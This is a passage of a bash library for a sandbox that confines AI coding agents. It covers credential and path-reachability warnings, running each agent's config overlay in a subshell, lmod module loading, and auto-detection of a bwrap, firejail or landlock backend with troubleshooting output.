            case "$_tag" in
                CRED_ENV)  [[ -n "$_val" ]] && _cred_env+=("$_val") ;;
                AUTH_MARK) [[ -n "$_val" ]] && _auth_mark+=("$_val") ;;
                WRITE)     [[ -n "$_val" ]] && _writable+=("$_val") ;;
                READ)      [[ -n "$_val" ]] && _readable+=("$_val") ;;
                HINT)      _hint="$_val" ;;
            esac
        done <<< "$_meta"

        # ─ Credential check ─
        # Only warn when the sandbox is actively MASKING credentials the
        # user has: env vars that are set but would be blocked, or auth
        # marker files that exist but are under a blocked/hidden path.
        # If the user simply hasn't set up the agent yet (no env var, no
        # auth files), that's not a sandbox concern — stay silent.
        # Auth markers (file-based credentials) suppress the warning:
        # if the agent can authenticate via files, blocking the env var
        # is harmless.
        local _has_auth_marker=false _m
        for _m in "${_auth_mark[@]}"; do
            [[ -e "$_m" ]] && { _has_auth_marker=true; break; }
        done

        if ! $_has_auth_marker; then
            local _masked_vars=() _v
            for _v in "${_cred_env[@]}"; do
                # Var is set in outer env but would NOT reach the sandbox
                [[ -n "${!_v:-}" ]] && ! _env_var_reachable "$_v" && _masked_vars+=("$_v")
            done

            if [[ ${#_masked_vars[@]} -gt 0 ]]; then
                echo "sandbox: warning: ${agent_name}: credentials present but blocked" >&2
                echo "  blocked env vars: ${_masked_vars[*]}" >&2
                echo "  add to ALLOWED_ENV_VARS in sandbox.conf to let them through" >&2
                echo "  silence with: SUPPRESS_AGENT_WARNINGS+=(\"${agent_name}\") in sandbox.conf" >&2
            fi
        fi

        # ─ Path reachability check ─
        local _path _unreachable=()
        for _path in "${_writable[@]}"; do
            _path_is_writable "$_path" || _unreachable+=("$_path (writable)")
        done
        for _path in "${_readable[@]}"; do
            _path_is_readable "$_path" || _unreachable+=("$_path (readable)")
        done
        if [[ ${#_unreachable[@]} -gt 0 ]]; then
            echo "sandbox: warning: ${agent_name}: paths not reachable inside sandbox:" >&2
            for _path in "${_unreachable[@]}"; do
                echo "  $_path" >&2
            done
            echo "  add the missing entries to HOME_WRITABLE / HOME_READONLY in sandbox.conf," >&2
            echo "  or silence with: SUPPRESS_AGENT_WARNINGS+=(\"${agent_name}\")" >&2
        fi
    done
}

# prepare_agent_configs PROJECT_DIR — run every agent's overlay.sh.
# All agents are always prepared (no detection); missing config dirs are
# pre-created by _ensure_writable_home_dirs so first-run in-sandbox auth
# persists.
#
# Each overlay runs in a SUBSHELL with the three staging arrays
# pre-cleared. The overlay's only channel back to the parent is a tagged
# line protocol on stdout: `ENV\t<value>`, `DIR\t<value>`, `FILE\t<value>`.
# This makes overlay mutations of permission-enforced globals (BLOCKED_*,
# HOME_*, ALLOWED_ENV_VARS, etc.) structurally impossible — they would
# die in the subshell and never reach the parent. No snapshot/diff
# guardrail is needed.
#
# The subshell still has filesystem access, so host-side side effects
# (merging CLAUDE.md / AGENTS.md, creating sandbox-config/ dirs,
# symlinking tokens) still work. A one-time ~1ms fork per agent on
# sandbox start replaces the per-start snapshot-and-compare.
#
# Staging-array values are paths and env var assignments of the form
# KEY=VALUE; real values never contain tabs or newlines, so the tagged
# protocol needs no escaping.
prepare_agent_configs() {
    local project_dir="$1"
    local agents_dir="$SANDBOX_DIR/agents"
    _AGENT_ENV_EXPORTS=()
    _AGENT_SANDBOX_CONFIG_DIRS=()
    _AGENT_PROTECTED_FILES=()

    [[ -d "$agents_dir" ]] || return 0
    [[ ${#ENABLED_AGENTS[@]} -gt 0 ]] || return 0

    # Pre-create missing HOME_WRITABLE entries so overlays see the real
    # config dirs (for symlinking) and first-time auth writes persist.
    _ensure_writable_home_dirs

    # Deploy user-customizable agent files (agent.md, settings.json)
    # to ~/.config/agent-sandbox/agents/. Overwrites unmodified copies
    # on upgrade; preserves user edits.
    _deploy_agent_files

    local agent_name agent_dir overlay
    for agent_name in "${ENABLED_AGENTS[@]}"; do
        agent_dir="$agents_dir/$agent_name/"
        [[ -d "$agent_dir" ]] || continue
        overlay="$agent_dir/overlay.sh"
        [[ -f "$overlay" ]] || continue

        # Source + run the overlay in a subshell and marshal its staged
        # outputs back via stdout. Command substitution aborts the
        # surrounding `set -e` script if the subshell itself fails
        # (e.g. syntax error in overlay, agent_prepare_config errors out)
        # — sandbox start is aborted rather than silently missing config.
        local _agent_out
        _agent_out="$(
            _AGENT_ENV_EXPORTS=()
            _AGENT_SANDBOX_CONFIG_DIRS=()
            _AGENT_PROTECTED_FILES=()
            # Shared symlink-safe helpers (agents/overlay-lib.sh): every
            # overlay file operation must go through them, since the
            # overlays write into sandbox-writable directories.
            # shellcheck disable=SC1091
            [[ -f "$agents_dir/overlay-lib.sh" ]] && source "$agents_dir/overlay-lib.sh"
            # shellcheck disable=SC1090
            source "$overlay"
            agent_prepare_config "$project_dir"
            printf 'ENV\t%s\n'  "${_AGENT_ENV_EXPORTS[@]:-}"
            printf 'DIR\t%s\n'  "${_AGENT_SANDBOX_CONFIG_DIRS[@]:-}"
            printf 'FILE\t%s\n' "${_AGENT_PROTECTED_FILES[@]:-}"
        )"

        # Parse tagged output back into the real arrays. Skip empty
        # values (printf with an empty array under :- emits one blank).
        local _tag _val
        while IFS=$'\t' read -r _tag _val; do
            [[ -n "$_val" ]] || continue
            case "$_tag" in
                ENV)  _AGENT_ENV_EXPORTS+=("$_val") ;;
                DIR)  _AGENT_SANDBOX_CONFIG_DIRS+=("$_val") ;;
                FILE) _AGENT_PROTECTED_FILES+=("$_val") ;;
            esac
        done <<< "$_agent_out"
    done
}

# ── Lmod module loading ─────────────────────────────────────────
#
# Load user-configured lmod modules before backend detection so that
# module-provided binaries (e.g., a newer bwrap) appear on PATH.

_load_sandbox_modules() {
    # Default to empty if not set (safe under set -u)
    SANDBOX_MODULES=("${SANDBOX_MODULES[@]+"${SANDBOX_MODULES[@]}"}")
    [[ ${#SANDBOX_MODULES[@]} -gt 0 ]] || return 0

    # Ensure the `module` shell function is available
    if ! type module &>/dev/null; then
        for _init in /etc/profile.d/lmod.sh \
                     /usr/share/lmod/lmod/init/bash \
                     /app/lmod/lmod/init/bash; do
            if [[ -f "$_init" ]]; then
                # shellcheck disable=SC1090
                source "$_init"
                break
            fi
        done
    fi

    if ! type module &>/dev/null; then
        echo "sandbox: warning: SANDBOX_MODULES set but 'module' command not available — skipping" >&2
        return 0
    fi

    for _mod in "${SANDBOX_MODULES[@]}"; do
        if ! module load "$_mod" 2>/dev/null; then
            echo "sandbox: warning: module '$_mod' not available — skipping" >&2
        fi
    done
}


# ── Backend detection ───────────────────────────────────────────

# SANDBOX_BACKEND can be set in sandbox.conf or environment.
# Values: auto (picks best available), bwrap, firejail, landlock
SANDBOX_BACKEND="${SANDBOX_BACKEND:-auto}"

detect_backend() {
    if [[ "$SANDBOX_BACKEND" != "auto" ]]; then
        # User explicitly requested a backend
        if [[ ! -f "$SANDBOX_DIR/backends/${SANDBOX_BACKEND}.sh" ]]; then
            echo "Error: Unknown backend '$SANDBOX_BACKEND'" >&2
            echo "  Available: bwrap, firejail, landlock" >&2
            exit 1
        fi
        # shellcheck disable=SC1090
        source "$SANDBOX_DIR/backends/${SANDBOX_BACKEND}.sh"
        if ! backend_available; then
            echo "Error: Requested backend '$SANDBOX_BACKEND' is not available on this system." >&2
            echo "  Host:   $(hostname 2>/dev/null || echo unknown)" >&2
            echo "  Kernel: $(uname -r 2>/dev/null || echo unknown)" >&2
            echo "  LSMs:   $(cat /sys/kernel/security/lsm 2>/dev/null || echo unknown)" >&2
            # bwrap-specific: backend_available already printed the
            # probe-resolved explanation when it failed; no extra version
            # echo needed because the probe reports it inline.
            exit 1
        fi
        return
    fi

    # Auto-detect: try bwrap first (mount namespace), then firejail (setuid),
    # then landlock (LSM — weakest isolation but works everywhere ≥ 5.13)
    # shellcheck disable=SC1090
    source "$SANDBOX_DIR/backends/bwrap.sh"
    if backend_available; then
        SANDBOX_BACKEND=bwrap
        return
    fi

    # shellcheck disable=SC1090
    source "$SANDBOX_DIR/backends/firejail.sh"
    if backend_available; then
        SANDBOX_BACKEND=firejail
        return
    fi

    # shellcheck disable=SC1090
    source "$SANDBOX_DIR/backends/landlock.sh"
    if backend_available; then
        SANDBOX_BACKEND=landlock
        return
    fi

    # Collect diagnostics for troubleshooting
    local _host _kernel _os _userns _lsm _bwrap_path _firejail_path
    _host="$(hostname 2>/dev/null || echo unknown)"
    _kernel="$(uname -r 2>/dev/null || echo unknown)"
    _os="$(. /etc/os-release 2>/dev/null && echo "$PRETTY_NAME" || echo unknown)"
    _bwrap_path="$(command -v bwrap 2>/dev/null || echo "not found")"
    _firejail_path="$(command -v firejail 2>/dev/null || echo "not found")"
    _userns="$(cat /proc/sys/user/max_user_namespaces 2>/dev/null || echo "unknown")"
    _lsm="$(cat /sys/kernel/security/lsm 2>/dev/null || echo "unknown")"

    echo "Error: No sandbox backend available." >&2
    echo "" >&2
    echo "  Host:       $_host" >&2
    echo "  OS:         $_os" >&2
    echo "  Kernel:     $_kernel" >&2
    echo "  LSMs:       $_lsm" >&2
    echo "  bwrap:      $_bwrap_path" >&2
    echo "  firejail:   $_firejail_path" >&2
    echo "  userns max: $_userns" >&2
    echo "" >&2
    # Render bwrap line from the probe outcome (set by backends/bwrap.sh
    # during its backend_available() call above), falling back to
    # heuristics when the probe didn't run or didn't classify.
    local _bwrap_summary
    case "${_BWRAP_PROBE_REASON:-}" in
        not-installed)    _bwrap_summary="binary not found" ;;
        version-too-old)  _bwrap_summary="installed but too old (need ≥ 0.4.0)" ;;
        binary-broken)    _bwrap_summary="binary present but unusable (--version failed)" ;;
        apparmor-userns)  _bwrap_summary="blocked by AppArmor / LSM userns restriction" ;;
        userns-disabled)  _bwrap_summary="kernel reports No permitted_caps (userns disabled)" ;;
        clone-denied)     _bwrap_summary="clone(CLONE_NEWUSER) denied (outer seccomp / max_user_namespaces=0)" ;;
        mount-namespace-denied) _bwrap_summary="mount-namespace setup denied (running inside another sandbox?)" ;;
        unknown)          _bwrap_summary="failed with unrecognised stderr (see message below)" ;;
        "")
            # Probe never ran (e.g., backends/bwrap.sh not sourced) —
            # fall back to coarse heuristics.
            if [[ "$_bwrap_path" == "not found" ]]; then
                _bwrap_summary="binary not found"
            elif echo "$_lsm" | grep -q apparmor && sysctl -n kernel.apparmor_restrict_unprivileged_userns 2>/dev/null | grep -q 1; then
                _bwrap_summary="blocked by AppArmor userns restriction"
            else
                _bwrap_summary="failed (check user namespace support)"
            fi ;;
        *)                _bwrap_summary="failed (${_BWRAP_PROBE_REASON})" ;;
    esac
    echo "  Tried:" >&2
    echo "    bwrap    — $_bwrap_summary" >&2
    echo "    firejail — $(if [[ "$_firejail_path" == "not found" ]]; then echo "binary not found"; else echo "failed (check setuid bit or seccomp support)"; fi)" >&2
    echo "    landlock — $(
        local _kmaj _kmin
        _kmaj="$(uname -r | cut -d. -f1)"
        _kmin="$(uname -r | cut -d. -f2)"
        if [[ "$_kmaj" -lt 5 ]] 2>/dev/null || { [[ "$_kmaj" -eq 5 ]] && [[ "$_kmin" -lt 13 ]]; } 2>/dev/null; then
            echo "kernel too old (need ≥ 5.13)"
        elif ! echo "$_lsm" | grep -q landlock; then
            echo "not in active LSM list"
        else
            echo "failed (check CONFIG_SECURITY_LANDLOCK)"
        fi
    )" >&2
    echo "" >&2
    echo "  Fix (in order of recommendation):" >&2
    echo "    Install bubblewrap:  sudo apt install bubblewrap" >&2
    echo "                         brew install bubblewrap  (user-local, no root)" >&2
    echo "    Install firejail:    sudo apt install firejail" >&2
    echo "    Or ensure kernel ≥ 5.13 with Landlock enabled." >&2
    # Surface the bwrap probe's actionable explanation, when one was
    # captured. Skip for "not-installed" — the generic Fix block above
    # already covers that case.
    if [[ -n "${_BWRAP_PROBE_MESSAGE:-}" && "${_BWRAP_PROBE_REASON:-}" != "not-installed" ]]; then
        echo "" >&2
        echo "  bwrap details:" >&2
        echo "    ${_BWRAP_PROBE_MESSAGE}" >&2
    fi
    exit 1
}

# ── Legacy compatibility ────────────────────────────────────────
# These functions are kept so that existing code that sources sandbox-lib.sh
# and calls build_bwrap_args() directly (e.g., srun-sandbox.sh) still works.
# New code should use detect_backend + backend_prepare + backend_exec.

# Detect on source if not already done (for scripts that source sandbox-lib.sh
# and immediately call build_bwrap_args).
_BACKEND_DETECTED=false

build_bwrap_args() {
    if [[ "$_BACKEND_DETECTED" == false ]]; then
        _load_sandbox_modules
        detect_backend
        _BACKEND_DETECTED=true
    fi
    _apply_agent_profiles
    prepare_agent_configs "$1"
    backend_prepare "$1"
}

# Expose BWRAP for legacy callers (resolved by bwrap backend)
# This is a no-op if landlock backend is loaded.
